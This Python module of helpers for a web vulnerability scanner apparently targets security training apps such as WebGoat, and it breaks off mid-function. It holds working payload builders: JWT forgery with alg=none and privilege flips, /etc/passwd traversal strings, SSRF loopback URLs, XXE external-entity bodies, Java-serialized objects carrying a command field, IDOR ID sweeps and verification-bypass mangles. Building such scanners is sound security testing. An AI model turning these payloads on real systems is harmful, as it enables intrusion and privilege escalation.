"""Assignment-form proof helpers (pure functions).

Stateful assignment/training APIs answer form submissions with a
structured success boolean (``completed``/``success``/``solved``/...)
plus feedback/output text, and often only work after the content page
carrying the form was opened in the same session. A success flip that
fires for an exploit payload but not for benign/false-condition
controls, combined with class evidence (SQL error text, unencoded
reflection, another identity's record), is machine-checkable proof.

These helpers only classify response bodies and package proof; the
scanner owns dispatch.
"""
from __future__ import annotations

import hashlib
import json
import re
from datetime import datetime, timezone
from typing import Any, Dict, Optional

_SUCCESS_KEYS = ("lessoncompleted", "completed", "success", "solved",
                 "correct", "passed", "assignmentcompleted", "iscomplete")


def parse_json_body(body: str) -> Optional[Dict[str, Any]]:
    text = (body or "").lstrip()
    if text.startswith(")]}'"):
        text = text[4:].lstrip()
    if not text.startswith("{"):
        return None
    try:
        data = json.loads(text)
    except ValueError:
        return None
    return data if isinstance(data, dict) else None


def success_state(body: str) -> Optional[bool]:
    """Structured success boolean from an assignment-shaped JSON body.

    Returns True/False when a recognized success field is present,
    None when the body carries no such oracle.
    """
    data = parse_json_body(body)
    if data is None:
        return None
    lowered = {str(k).lower().replace("_", ""): v
               for k, v in data.items()}
    for key in _SUCCESS_KEYS:
        value = lowered.get(key)
        if isinstance(value, bool):
            return value
    return None


def identity_fields(body: str) -> Dict[str, Any]:
    """Identity-ish fields from a JSON record (own/other comparison).

    Assignment wrappers nest the record in an ``output`` string; look
    one level in when the top level has no identity fields.
    """
    data = parse_json_body(body)
    if data is None:
        return _kv_map_fields(body or "")
    keys = ("userid", "user_id", "id", "username", "name", "email",
            "role", "accountid", "account_id")
    lowered = {str(k).lower(): v for k, v in data.items()}
    found = {k: lowered[k] for k in keys if k in lowered}
    if found:
        return found
    for value in data.values():
        if isinstance(value, str) and value.lstrip().startswith("{"):
            nested = identity_fields(value)
            if nested:
                return nested
        if isinstance(value, dict):
            vl = {str(k).lower(): v for k, v in value.items()}
            nested = {k: vl[k] for k in keys if k in vl}
            if nested:
                return nested
    return {}


def quote_snippet(body: str, quote: str, width: int = 400) -> str:
    idx = (body or "").find(quote)
    if idx < 0:
        return (body or "")[:width]
    start = max(0, idx - 120)
    return body[start:idx + len(quote) + width]


def build_proof(*, method: str, url: str, page_url: str, payload: str,
                status: int, body: str, evidence_quote: str,
                delta: str, controls: Dict[str, Any]) -> Dict[str, Any]:
    return {
        "validator": "assignment_proof",
        "verified_at": datetime.now(timezone.utc).isoformat(),
        "request": {"method": method, "url": url, "payload": payload,
                    "primed_page": page_url, "authenticated": True},
        "response": {
            "status": status,
            "body_hash": hashlib.sha256(
                body.encode("utf-8", "ignore")).hexdigest(),
            "body_snippet": quote_snippet(body, evidence_quote),
            "content_length": len(body),
        },
        "observed_delta": delta,
        "evidence_quote": evidence_quote,
        "controls": controls,
        # Assignment proof is differential by construction: benign /
        # false / garbage controls ran and stayed silent, or the
        # caller would not emit. A control that itself succeeded
        # (false/garbage/wrong *_success) fired.
        "negative_control": {
            "kind": "assignment_controls",
            "status": (
                "missing" if not controls else
                "fired" if any(
                    k.endswith("_success") and v is True and any(
                        neg in k for neg in (
                            "false", "garbage", "wrong", "benign",
                            "control", "escaped", "nonexistent"))
                    for k, v in controls.items())
                else "silent"),
            "signal_present": bool(controls) and any(
                k.endswith("_success") and v is True and any(
                    neg in k for neg in (
                        "false", "garbage", "wrong", "benign",
                        "control", "escaped", "nonexistent"))
                for k, v in controls.items()),
        },
    }


_ID_PARAM_RE = re.compile(
    r"(?:^|_)(?:id|userid|user_id|account|accountid|customer|member|"
    r"order|profile)(?:_|$)|(?:user|account|customer|member)id$",
    re.IGNORECASE)


def is_id_param(name: str) -> bool:
    return bool(_ID_PARAM_RE.search(name or ""))


# ---------------------------------------------------------------------------
# Cross-identity / sparse-neighbour IDOR helpers
# ---------------------------------------------------------------------------

_KV_MAP_RE = re.compile(r"\{([^{}]*=[^{}]*)\}")


def _kv_map_fields(text: str) -> Dict[str, Any]:
    """Identity fields from a ``{role=3, name=X, userId=42}`` record.

    Stateful assignment APIs often nest the record as a language-level
    map string inside ``output`` instead of JSON; that is still the
    other identity's record and must parse as evidence.
    """
    keys = ("userid", "user_id", "id", "username", "name", "email",
            "role", "accountid", "account_id")
    for match in _KV_MAP_RE.finditer(text or ""):
        found: Dict[str, Any] = {}
        for pair in match.group(1).split(","):
            if "=" not in pair:
                continue
            key, value = pair.split("=", 1)
            key = key.strip().lower()
            if key in keys:
                found[key] = value.strip().strip("'\"")
        if found:
            return found
    return {}


def neighbour_ids(own_id: str, radius: int = 16) -> list:
    """Bounded interleaved neighbour sweep around a numeric own id.

    Other records are rarely at exactly +1: seeded/training data and
    real tables both leave gaps, so probe +d/-d pairs out to a small
    radius (32 requests worst case, stop on first proof).
    """
    if not str(own_id).isdigit():
        return []
    base = int(own_id)
    out = []
    for d in range(1, radius + 1):
        out.append(str(base + d))
        if base - d > 0:
            out.append(str(base - d))
    return out


# ---------------------------------------------------------------------------
# Assignment-form JWT tampering helpers
# ---------------------------------------------------------------------------

_JWT_RE = re.compile(r"\beyJ[A-Za-z0-9_-]{8,}\.[A-Za-z0-9_-]{2,}\."
                     r"[A-Za-z0-9_-]*\b")
_ISSUER_HINT_RE = re.compile(
    r"(?:^|/)(?:login|token|auth|session|signin|sign-in)(?:[/_?]|$)",
    re.IGNORECASE)
_QUOTED_PATH_RE = re.compile(r"""['"]([A-Za-z0-9_./\-]+(?:\?[A-Za-z0-9_=&\-]*)?)['"]""")


def find_jwts(text: str) -> list:
    seen: Dict[str, None] = {}
    for tok in _JWT_RE.findall(text or ""):
        seen.setdefault(tok, None)
    return list(seen)


def issuer_candidates(page_body: str, page_url: str) -> list:
    """Token-issuer URLs quoted in page JS/HTML, resolved vs the page.

    Assignment pages commonly wire a sibling ``.../login?user=`` or
    ``.../gettoken`` call in inline JS; the issuer sets the token
    cookie (or returns the token) that the assignment form then
    consumes. Only same-page relative paths with an auth-ish segment
    qualify, bounded to four.
    """
    from urllib.parse import urljoin, urlparse

    out: Dict[str, None] = {}
    # Quoted JS paths plus unquoted paths in page text/solutions
    # (``GET http://host/app/vote/login?user=Tom``).
    raws = _QUOTED_PATH_RE.findall(page_body or "")
    raws += re.findall(
        r"(?:https?://[^/\s\"'<>]+)?((?:/[A-Za-z0-9_.\-]+)+"
        r"/(?:login|token|auth|session|signin|sign-in)"
        r"(?:\?[A-Za-z0-9_]+=[A-Za-z0-9_.\-]*)?)",
        page_body or "", re.IGNORECASE)
    for raw in raws:
        if not _ISSUER_HINT_RE.search(raw):
            continue
        if raw.endswith((".js", ".css", ".png", ".html")):
            continue
        url = urljoin(page_url, raw)
        if urlparse(url).netloc != urlparse(page_url).netloc:
            continue
        out.setdefault(url, None)
        if len(out) >= 4:
            break
    return list(out)


def page_forms(page_body: str, page_url: str) -> list:
    """(method, action_url, field_names) for forms in a content page.

    Catalog target collection drops no-field forms (nothing to fuzz),
    but a no-field assignment form can still be the JWT consumer:
    the token rides in a cookie, not a field.
    """
    from urllib.parse import urljoin

    forms = []
    for match in re.finditer(
            r"<form\b([^>]*)>(.*?)</form>", page_body or "",
            re.IGNORECASE | re.DOTALL):
        attrs, inner = match.group(1), match.group(2)
        action_m = re.search(r'action\s*=\s*["\']([^"\']*)["\']', attrs,
                             re.IGNORECASE)
        method_m = re.search(r'method\s*=\s*["\']?(\w+)', attrs,
                             re.IGNORECASE)
        action = urljoin(page_url, action_m.group(1)) if action_m \
            else page_url
        fields = re.findall(r'<input[^>]*\bname\s*=\s*["\']([^"\']+)',
                            inner, re.IGNORECASE)
        forms.append(((method_m.group(1).upper() if method_m else "GET"),
                      action, fields))
    return forms


def flip_privilege_claims(claims: Dict[str, Any]):
    """(new_claims, changed_keys): raise privilege-shaped claims.

    Preserves value types (``"false"`` -> ``"true"``, ``False`` ->
    ``True``) because strict claim parsers compare as strings.
    """
    new = dict(claims)
    changed = []
    for key, value in claims.items():
        lk = str(key).lower()
        if lk in ("admin", "is_admin", "isadmin", "is_superuser",
                  "superuser", "staff", "is_staff"):
            if value is True or str(value).lower() == "true":
                continue
            new[key] = "true" if isinstance(value, str) else True
            changed.append(key)
        elif lk in ("role", "roles", "authorities", "scope", "scopes",
                    "permissions", "groups"):
            if isinstance(value, list):
                if not any("admin" in str(v).lower() for v in value):
                    new[key] = list(value) + ["ROLE_ADMIN"]
                    changed.append(key)
            elif isinstance(value, str) and "admin" not in value.lower():
                new[key] = "admin"
                changed.append(key)
    if not changed:
        # No privilege claim present: add the canonical one; a server
        # that never verifies signatures may still honour it.
        new["admin"] = True
        changed.append("admin")
    return new, changed


def jwt_variants(token: str, context=()):
    """(controls, forged) token variants for differential proof.

    Controls: original token, garbage-signature twin. Forged:
    privilege-flipped claims under alg=none, flipped claims keeping
    the original signature, and -- when the HMAC secret is in the
    bounded offline dictionary -- flipped claims correctly re-signed.
    Each entry is (label, token).
    """
    import base64 as _b64
    import hashlib as _hl
    import hmac as _hmac

    from .scanners.jwt import decode_jwt, weak_secret_match

    decoded = decode_jwt(token)
    if not decoded:
        return [], []
    header, claims, sig = decoded

    def enc(obj) -> str:
        raw = json.dumps(obj, separators=(",", ":")).encode()
        return _b64.urlsafe_b64encode(raw).rstrip(b"=").decode()

    flipped, _changed = flip_privilege_claims(claims)
    head, payload, _s = token.split(".")
    garbage = f"{head}.{payload}." + _b64.urlsafe_b64encode(
        b"invalid-signature-bytes-000000").rstrip(b"=").decode()
    controls = [("original", token), ("garbage_signature", garbage)]
    forged = [
        ("alg_none_privilege_flip",
         f"{enc({'alg': 'none', 'typ': 'JWT'})}.{enc(flipped)}."),
        ("privilege_flip_kept_signature",
         f"{head}.{enc(flipped)}.{sig}"),
    ]
    secret = weak_secret_match(token, header, claims, context=context)
    if secret:
        alg = str(header.get("alg") or "HS256").upper()
        digest = {"HS256": _hl.sha256, "HS384": _hl.sha384,
                  "HS512": _hl.sha512}.get(alg, _hl.sha256)
        signing = f"{head}.{enc(flipped)}"
        mac = _hmac.new(secret.encode(), signing.encode(), digest)
        resigned = signing + "." + _b64.urlsafe_b64encode(
            mac.digest()).rstrip(b"=").decode()
        forged.append(("weak_secret_resigned_privilege_flip", resigned))
    return controls, forged


# ---------------------------------------------------------------------------
# Remaining assignment-oracle classes (generic catalog shapes)
# ---------------------------------------------------------------------------
# Each helper only shapes payloads / classifies form structure; the
# scanner owns dispatch and requires benign + negative controls to
# stay silent while the exploit probe flips the success oracle (or
# produces class evidence such as a passwd signature).

_URL_PARAM_RE = re.compile(
    r"(?:^|_)(?:url|uri|link|href|src|fetch|proxy|callback|webhook|"
    r"endpoint|feed|imageurl|image_url)(?:_|$)|(?:url|uri)$",
    re.IGNORECASE)
_FILE_PARAM_RE = re.compile(
    r"(?:^|_)(?:file|filename|filepath|path|doc|document|template|"
    r"include|download|attachment)(?:_|$)|(?:file|path)$",
    re.IGNORECASE)
_VERIFY_FIELD_RE = re.compile(
    r"sec(?:urity)?_?question|answer|otp|one_?time|verify|"
    r"verification|captcha|challenge_?response", re.IGNORECASE)
_PRIVILEGE_FIELD_RE = re.compile(
    r"^(?:role|roles|is_?admin|admin|is_?superuser|superuser|"
    r"privilege|access_?level|user_?type|account_?type|group)$",
    re.IGNORECASE)


def is_url_param(name: str) -> bool:
    return bool(_URL_PARAM_RE.search(name or ""))


def is_file_param(name: str, original: str = "") -> bool:
    if _FILE_PARAM_RE.search(name or ""):
        return True
    value = str(original or "")
    return bool(re.search(r"\.(?:txt|png|jpe?g|gif|pdf|xml|json|"
                          r"properties|log)$", value, re.IGNORECASE)
                and "/" in value)


def ssrf_loopback_payloads(base_url: str, page_url: str = "") -> list:
    """Loopback fetch targets on the target's own port only.

    Assignment SSRF proof is the server fetching its own internal
    surface; cloud-metadata / external probing stays with the
    generic SSRF family and its own evidence rules. Variants cover
    hostname filters (127.0.0.1 vs localhost vs 0.0.0.0 vs integer
    form) against the primed page and the action's parent path.
    """
    from urllib.parse import urlparse

    parsed = urlparse(base_url or "")
    if not parsed.netloc:
        return []
    scheme = parsed.scheme or "http"
    port = f":{parsed.port}" if parsed.port else ""
    page_path = urlparse(page_url or "").path or "/"
    parent = re.sub(r"/[^/]*$", "/", parsed.path or "/")
    hosts = ["127.0.0.1", "localhost", "0.0.0.0", "2130706433"]
    out: Dict[str, None] = {}
    for host in hosts:
        out.setdefault(f"{scheme}://{host}{port}{page_path}", None)
    out.setdefault(f"{scheme}://127.0.0.1{port}{parent}", None)
    return list(out)[:5]


def traversal_payloads() -> list:
    return [
        "../../../../etc/passwd",
        "....//....//....//....//etc/passwd",
        "..%2f..%2f..%2f..%2fetc%2fpasswd",
        "/etc/passwd",
    ]


_VERIFY_SELECTOR_RE = re.compile(
    r"^verif(?:y|ication)[_-]?(?:method|type|mode|channel)$",
    re.IGNORECASE)


def verification_fields(all_params: Dict[str, Any]) -> list:
    """Security-question / OTP / verification answer fields.

    A ``verifyMethod``-shaped field is a required method selector,
    not an answer: removing or mangling it only 400s, and treating
    it as an answer field poisons every differential.
    """
    return [k for k in (all_params or {})
            if _VERIFY_FIELD_RE.search(str(k))
            and not _VERIFY_SELECTOR_RE.match(str(k))]


def field_name_mangles(fields) -> list:
    """(label, overrides) renaming every field, exact name removed.

    Servers that look verification answers up by exact name in a
    parameter map may treat a renamed field (array notation, dot
    or trailing-space suffix) as "not provided" and skip the
    check, even when outright omission is checked. Overrides use
    None to drop the exact name; the mangled twin carries a wrong
    answer, so a flip cannot be a correct-answer accident.
    """
    attempts = []
    for label, suffix in (("array-notation", "[]"),
                          ("dot-mangle", ".x"),
                          ("space-mangle", " ")):
        overrides: Dict[str, Any] = {}
        for field in fields or []:
            overrides[field] = None
            overrides[f"{field}{suffix}"] = "wrwrong123"
        attempts.append((label, overrides))
    return attempts


def privilege_fields(all_params: Dict[str, Any]) -> list:
    return [k for k in (all_params or {})
            if _PRIVILEGE_FIELD_RE.search(str(k))]


def tamper_serialized(value: str) -> Optional[str]:
    """Same-length value tamper of a serialized-object token.

    Recognizes Java (base64 ``\\xac\\xed``), PHP (``O:n:"..."``) and
    pickle (base64 ``\\x80``) shapes. The longest value-like printable
    string (no dots/slashes, so not a class name) is replaced with
    same-length ``A``s: length prefixes stay valid, so a server that
    deserializes and acts on the object sees a different value while
    a server that merely echoes/validates the token does not flip.
    Returns None when the value is not serialized-shaped.
    """
    import base64 as _b64

    text = str(value or "").strip()
    if not text:
        return None
    # PHP serialized object: s:<len>:"<value>"; pairs.
    if re.match(r'O:\d+:"', text):
        best = None
        for m in re.finditer(r's:(\d+):"([^"]*)";', text):
            val = m.group(2)
            if len(val) >= 4 and "." not in val and "/" not in val:
                if best is None or len(val) > len(best.group(2)):
                    best = m
        if best is None:
            return None
        val = best.group(2)
        return (text[:best.start(2)] + "A" * len(val)
                + text[best.end(2):])
    try:
        raw = _b64.b64decode(text, validate=True)
    except Exception:
        return None
    if not (raw.startswith(b"\xac\xed") or raw[:1] == b"\x80"
            or b"sr\x00" in raw[:16]):
        return None
    best = None
    for m in re.finditer(rb"[\x20-\x7e]{4,}", raw):
        val = m.group(0)
        if b"." in val or b"/" in val or b" " in val:
            continue
        if best is None or len(val) > len(best.group(0)):
            best = m
    if best is None:
        return None
    mutated = (raw[:best.start()] + b"A" * len(best.group(0))
               + raw[best.end():])
    if mutated == raw:
        return None
    return _b64.b64encode(mutated).decode()


def xxe_bodies(field: str, canary: str):
    """(benign, internal-entity, undefined-entity control) XML bodies.

    Root/element names derive from the form field (comment/text/
    message shapes); the entity body proves expansion only when the
    canary emerges in the response and the oracle flips, while the
    undefined-entity control must stay silent.
    """
    element = re.sub(r"[^A-Za-z0-9_.-]", "", field or "") or "text"
    if not re.match(r"[A-Za-z_]", element):
        element = "text"
    benign = (f'<?xml version="1.0" encoding="UTF-8"?>'
              f"<comment><{element}>wrbenign123</{element}></comment>")
    entity = (f'<?xml version="1.0" encoding="UTF-8"?>'
              f'<!DOCTYPE comment [<!ENTITY wrxxe "{canary}">]>'
              f"<comment><{element}>&wrxxe;</{element}></comment>")
    control = (f'<?xml version="1.0" encoding="UTF-8"?>'
               f"<comment><{element}>&wrxxe;</{element}></comment>")
    return benign, entity, control


def xxe_external_body(field: str, system_id: str) -> str:
    element = re.sub(r"[^A-Za-z0-9_.-]", "", field or "") or "text"
    if not re.match(r"[A-Za-z_]", element):
        element = "text"
    return (f'<?xml version="1.0" encoding="UTF-8"?>'
            f'<!DOCTYPE comment [<!ENTITY wrxxe SYSTEM '
            f'"{system_id}">]>'
            f"<comment><{element}>&wrxxe;</{element}></comment>")


_ADMIN_SEGMENT_RE = re.compile(
    r"/(?:admin|manage|management|console|users|user-management|"
    r"settings|config|dashboard)(?:[/_?-]|$)", re.IGNORECASE)


def admin_link_candidates(page_body: str, page_url: str) -> list:
    """Hidden admin-ish links in a catalog content page.

    A visible admin link may be legitimate navigation for an admin
    session; a link the page hides (display:none / hidden / comment)
    yet the server honours for this session is the missing
    function-level access shape. Bounded, same-origin.

    Catalog pages under a servlet context prefix often carry
    context-relative hrefs (``/access-control/users`` on a page at
    ``/WebGoat/...``): the context-prefixed resolution is tried
    first, the raw root-relative one second.
    """
    from urllib.parse import urljoin, urlparse

    body = page_body or ""
    hidden_spans = []
    for m in re.finditer(
            r"(?:display\s*:\s*none|visibility\s*:\s*hidden|"
            r"\shidden(?:\s|>|=)|class\s*=\s*[\"'][^\"']*hidden|"
            r"<!--)", body, re.IGNORECASE):
        hidden_spans.append((max(0, m.start() - 200),
                             m.start() + 600))
    if not hidden_spans:
        return []
    hrefs = []
    for m in re.finditer(r'href\s*=\s*["\']([^"\']+)["\']', body,
                         re.IGNORECASE):
        href = m.group(1)
        if not _ADMIN_SEGMENT_RE.search(href):
            continue
        if not any(start <= m.start() <= end
                   for start, end in hidden_spans):
            continue
        if href not in hrefs:
            hrefs.append(href)
    page_parts = urlparse(page_url)
    prefix = ""
    segments = [s for s in page_parts.path.split("/") if s]
    if len(segments) > 1:
        prefix = "/" + segments[0]
    out: Dict[str, None] = {}
    # Context-prefixed resolutions first, raw resolutions second,
    # so the bound cannot starve a later hidden collection.
    for prefixed in (True, False):
        for href in hrefs:
            candidate = href
            if prefixed:
                if not prefix or not href.startswith("/") \
                        or href.startswith(prefix + "/"):
                    continue
                candidate = prefix + href
            url = urljoin(page_url, candidate)
            if urlparse(url).netloc != page_parts.netloc:
                continue
            out.setdefault(url, None)
    return list(out)[:6]


_USER_COLLECTION_RE = re.compile(
    r"/(?:users|user-management)(?:[-_/]|$)", re.IGNORECASE)


def is_user_collection_url(url: str) -> bool:
    """Hidden link points at a user-collection endpoint."""
    from urllib.parse import urlparse

    return bool(_USER_COLLECTION_RE.search(
        urlparse(url or "").path or ""))


def user_creation_admin(body: str, username: str):
    """Admin flag echoed for a created user, or None.

    Returns True/False only when the JSON body echoes the exact
    canary username we submitted (proof the record is ours);
    None when there is no such echo or no boolean admin field.
    """
    data = parse_json_body(body)
    if not data:
        return None
    lowered = {str(k).lower(): v for k, v in data.items()}
    if lowered.get("username") != username:
        return None
    admin = lowered.get("admin")
    return admin if isinstance(admin, bool) else None


def success_quote(body: str) -> str:
    """Short verbatim quote evidencing the oracle flip."""
    for line in (body or "").splitlines():
        low = line.lower()
        if '"completed": true' in low or '"success": true' in low \
                or "lessoncompleted" in low and "true" in low \
                or "congrat" in low:
            return line.strip()[:200]
    return (body or "")[:200]


def admin_menu_names(page_body: str) -> list:
    """Candidate hidden-menu names from admin-ish links in a page.

    Link text first (``Users``), then the last path segment in
    title/lower form (``users``/``Users``), deduplicated. Used to
    answer hidden-menu assignment forms whose fields ask which
    menu items the page hides; the form itself is the oracle, so
    visible dropdown links count as candidates here (unlike
    ``admin_link_candidates``, which needs hidden markup).
    """
    out: Dict[str, None] = {}
    for m in re.finditer(
            r'<a\b[^>]*href\s*=\s*["\']([^"\']+)["\'][^>]*>'
            r'\s*([^<]{1,40}?)\s*</a>', page_body or "",
            re.IGNORECASE):
        href, text = m.group(1), m.group(2).strip()
        if not _ADMIN_SEGMENT_RE.search(href):
            continue
        seg = href.rstrip("/").rsplit("/", 1)[-1]
        # Hyphenated collection variants (users-admin-fix) are
        # endpoints, not menu labels: only their link text counts,
        # else a derived "Users Admin Fix" displaces real items.
        cands = (text,) if "-" in seg else \
            (text, seg.title(), seg.lower())
        for cand in cands:
            if cand and len(cand) <= 40 and \
                    cand.lower() not in {k.lower() for k in out}:
                out.setdefault(cand, None)
    return list(out)[:8]


def flag_value(body: str) -> str:
    """Flag/token value from a JSON assignment response, or ''."""
    data = parse_json_body(body)
    if not data:
        return ""
    for key, val in data.items():
        if re.search(r"flag|token|code", str(key), re.IGNORECASE) \
                and isinstance(val, (str, int)) \
                and str(val).strip() \
                and str(val).lower() not in ("true", "false"):
            return str(val).strip()
    return ""


# ---------------------------------------------------------------------------
# Page-shape candidates: SSRF sibling/page URLs, Java gadget class,
# multipart upload forms (generic catalog shapes, no lesson names)
# ---------------------------------------------------------------------------

def page_text(page_body: str) -> str:
    """Visible text of a catalog page (tags stripped, entities decoded)."""
    import html as _html

    text = re.sub(r"<script.*?</script>|<style.*?</style>", " ",
                  page_body or "", flags=re.IGNORECASE | re.DOTALL)
    text = re.sub(r"<[^>]+>", " ", text)
    return re.sub(r"\s+", " ", _html.unescape(text)).strip()


_SIBLING_STOP = {"the", "a", "an", "this", "that", "image", "picture",
                 "file", "resource", "resources", "page", "information",
                 "request", "other", "things", "internal", "external",
                 "data", "content", "server", "browser"}


def ssrf_sibling_candidates(original: str, page_body: str) -> list:
    """Same-directory sibling resources for a relative fetch value.

    A fetch form whose value is a relative resource path
    (``images/tom.png``) is often whitelisted to that directory;
    loopback payloads are rejected but a sibling resource the page
    itself names (``display Jerry``, an element id ending
    ``_display_jerry``, or another ``images/*.png`` path in the
    page) is fetched server-side. Candidates are bounded and never
    include the original basename.
    """
    value = str(original or "").strip()
    m = re.match(r"^((?:[\w.-]+/)*)([\w-]+)(\.[A-Za-z0-9]{2,5})$", value)
    if not m or "://" in value:
        return []
    directory, base, ext = m.group(1), m.group(2).lower(), m.group(3)
    names: Dict[str, None] = {}

    def add(name: str):
        name = (name or "").strip().lower()
        if name and name != base and name not in _SIBLING_STOP \
                and re.fullmatch(r"[a-z0-9_-]+", name):
            names.setdefault(name, None)

    body = page_body or ""
    # Other same-directory resources referenced by the page.
    if directory:
        for hit in re.findall(
                re.escape(directory) + r"([\w-]+)" + re.escape(ext),
                body, re.IGNORECASE):
            add(hit)
    text = page_text(body)
    for hit in re.findall(
            r"\b(?:display|show)\s+(?:the\s+)?([A-Za-z][\w-]{1,30})\b",
            text):
        add(hit)
    # Element ids that encode a display/fetch target as last token.
    for element_id in re.findall(r'id\s*=\s*["\']([^"\']+)["\']', body):
        tokens = [t for t in re.split(r"[_-]+", element_id.lower())
                  if t]
        if any(t in ("display", "show", "fetch", "load")
               for t in tokens[:-1]):
            add(tokens[-1])
    for hit in re.findall(
            r"\b(?:fetch|load|get|retrieve)\s+(?:the\s+)?"
            r"([A-Za-z][\w-]{1,30})\b", text):
        add(hit)
    return [f"{directory}{name}{ext}" for name in list(names)[:6]]


_FETCH_CONTEXT_RE = re.compile(
    r"\b(?:fetch|gets? information from|information from|"
    r"request to|load|retrieve|download)\b[^.!?]{0,40}$",
    re.IGNORECASE)


def ssrf_page_urls(page_body: str, target_url: str = "") -> list:
    """Absolute URLs the page presents as a server-side fetch target.

    Only URLs whose surrounding text carries a fetch verb qualify
    (reference/how-to links do not); same-origin URLs are left to
    the loopback family. Bounded to three.
    """
    from urllib.parse import urlparse

    text = page_text(page_body)
    target_host = urlparse(target_url or "").netloc.lower()
    out: Dict[str, None] = {}
    for m in re.finditer(r"https?://[^\s\"'<>)\]]+", text):
        url = m.group(0).rstrip(".,;")
        if urlparse(url).netloc.lower() == target_host:
            continue
        if re.search(r"\.(?:html?|md|pdf|css|js)$", url, re.IGNORECASE):
            continue
        context = text[max(0, m.start() - 70):m.start()]
        if not _FETCH_CONTEXT_RE.search(context):
            continue
        out.setdefault(url, None)
        if len(out) >= 3:
            break
    return list(out)


def delay_seconds(page_body: str, default: int = 5) -> int:
    m = re.search(r"delay[^0-9]{0,60}(\d{1,2})\s*second",
                  page_text(page_body), re.IGNORECASE)
    if m:
        return max(3, min(8, int(m.group(1))))
    return default


_JAVA_FIELD_RE = re.compile(
    r"\bprivate\s+(?!static\b|final\s+static\b)"
    r"([\w.]+(?:<[^>]+>)?)\s+(\w+)\s*;")


def parse_java_serializable(page_body: str) -> Optional[Dict[str, Any]]:
    """Serializable class definition printed in a catalog page.

    Returns {package, class, uid, fields:[(type, name)]} or None.
    Training/catalog pages commonly print the gadget class source;
    that printed contract is the generic shape a scanner can build
    a serialized object from without lesson-specific knowledge.
    """
    text = page_text(page_body)
    pkg = re.search(r"\bpackage\s+([\w.]+)\s*;", text)
    cls = re.search(r"\bclass\s+(\w+)\s+implements\s+Serializable\b",
                    text)
    if not pkg or not cls:
        return None
    uid_m = re.search(r"serialVersionUID\s*=\s*(-?\d+)\s*L?\s*;", text)
    fields = []
    for ftype, fname in _JAVA_FIELD_RE.findall(text):
        if fname == "serialVersionUID":
            continue
        fields.append((ftype.split("<")[0], fname))
    if not fields:
        return None
    return {"package": pkg.group(1), "class": cls.group(1),
            "uid": int(uid_m.group(1)) if uid_m else None,
            "fields": fields[:12]}


def java_uid_candidates(page_uid) -> list:
    """Printed UID first, then small variants (pages go stale)."""
    out: Dict[int, None] = {}
    for uid in (page_uid, 1, 2, 0, 3):
        if isinstance(uid, int):
            out.setdefault(uid, None)
    return list(out)[:5]


_ACTION_FIELD_RE = re.compile(r"action|command|exec|cmd|script",
                              re.IGNORECASE)
_JAVA_PRIMITIVE = {"boolean": ("Z", 1), "byte": ("B", 1),
                   "char": ("C", 2), "short": ("S", 2),
                   "int": ("I", 4), "long": ("J", 8),
                   "float": ("F", 4), "double": ("D", 8)}
_JAVA_OBJECT_SIG = {
    "String": "Ljava/lang/String;",
    "LocalDateTime": "Ljava/time/LocalDateTime;",
    "LocalDate": "Ljava/time/LocalDate;",
    "Instant": "Ljava/time/Instant;",
    "Integer": "Ljava/lang/Integer;", "Long": "Ljava/lang/Long;",
    "Boolean": "Ljava/lang/Boolean;", "Double": "Ljava/lang/Double;",
    "Object": "Ljava/lang/Object;",
}


def _java_utf(text: str) -> bytes:
    raw = text.encode("utf-8", "ignore")[:65535]
    return len(raw).to_bytes(2, "big") + raw


def _java_time_ser(ftype: str, now) -> bytes:
    """java.time.Ser externalizable stream for a current timestamp.

    Freshness-checking readObject implementations reject stale or
    null timestamps, so time fields carry the scan-time clock.
    """
    if ftype == "LocalDateTime":
        payload = (b"\x05" + now.year.to_bytes(4, "big", signed=True)
                   + bytes([now.month, now.day, now.hour, now.minute,
                            now.second])
                   + (now.microsecond * 1000).to_bytes(4, "big"))
    elif ftype == "LocalDate":
        payload = (b"\x03" + now.year.to_bytes(4, "big", signed=True)
                   + bytes([now.month, now.day]))
    else:  # Instant
        import calendar

        epoch = calendar.timegm(now.timetuple())
        payload = (b"\x02" + epoch.to_bytes(8, "big", signed=True)
                   + (now.microsecond * 1000).to_bytes(4, "big"))
    return (b"\x73\x72" + _java_utf("java.time.Ser")
            + bytes.fromhex("955d84ba1b2248b2")
            + b"\x0c\x00\x00\x78\x70\x77" + bytes([len(payload)])
            + payload + b"\x78")


def build_java_serialized(class_info: Dict[str, Any], uid: int,
                          action_value: str, now=None) -> str:
    """Base64 Java-serialized object for a page-printed class.

    The action/command-shaped String field carries ``action_value``
    (callers use a harmless ``sleep N`` / ``echo`` differential);
    other Strings are benign, time fields are current, remaining
    object fields are null, primitives are zero/false.
    """
    import base64 as _b64
    import datetime as _dt

    now = now or _dt.datetime.now()
    fields = list(class_info.get("fields") or [])
    string_fields = [n for t, n in fields if t == "String"]
    action_field = next(
        (n for n in string_fields if _ACTION_FIELD_RE.search(n)),
        string_fields[-1] if string_fields else None)
    # Java stream order: primitives by name, then objects by name.
    prims = sorted((f for f in fields if f[0] in _JAVA_PRIMITIVE),
                   key=lambda f: f[1])
    objects = sorted((f for f in fields
                      if f[0] not in _JAVA_PRIMITIVE),
                     key=lambda f: f[1])
    ordered = prims + objects
    out = bytearray(b"\xac\xed\x00\x05\x73\x72")
    out += _java_utf(f"{class_info['package']}.{class_info['class']}")
    out += int(uid).to_bytes(8, "big", signed=True)
    out += b"\x02" + len(ordered).to_bytes(2, "big")
    for ftype, fname in ordered:
        if ftype in _JAVA_PRIMITIVE:
            out += _JAVA_PRIMITIVE[ftype][0].encode() + _java_utf(fname)
        else:
            sig = _JAVA_OBJECT_SIG.get(
                ftype.rsplit(".", 1)[-1],
                "L" + ftype.replace(".", "/") + ";")
            out += b"L" + _java_utf(fname) + b"\x74" + _java_utf(sig)
    out += b"\x78\x70"
    for ftype, fname in ordered:
        if ftype in _JAVA_PRIMITIVE:
            out += b"\x00" * _JAVA_PRIMITIVE[ftype][1]
        elif ftype == "String":
            value = action_value if fname == action_field else "wrtest"
            out += b"\x74" + _java_utf(value)
        elif ftype in ("LocalDateTime", "LocalDate", "Instant"):
            out += _java_time_ser(ftype, now)
        else:
            out += b"\x70"  # TC_NULL
    return _b64.b64encode(bytes(out)).decode()


def multipart_forms(page_body: str, page_url: str) -> list:
    """Forms carrying a file input: action + field descriptors.

    Each field keeps name/type/id/value: some pages rename the
    file part to the input id via JS before submit, so both names
    are candidate part names for the scanner to differential-test.
    """
    from urllib.parse import urljoin

    forms = []
    for match in re.finditer(r"<form\b([^>]*)>(.*?)</form>",
                             page_body or "",
                             re.IGNORECASE | re.DOTALL):
        attrs, inner = match.group(1), match.group(2)
        fields = []
        for tag in re.finditer(r"<input\b[^>]*>", inner, re.IGNORECASE):
            raw = tag.group(0)

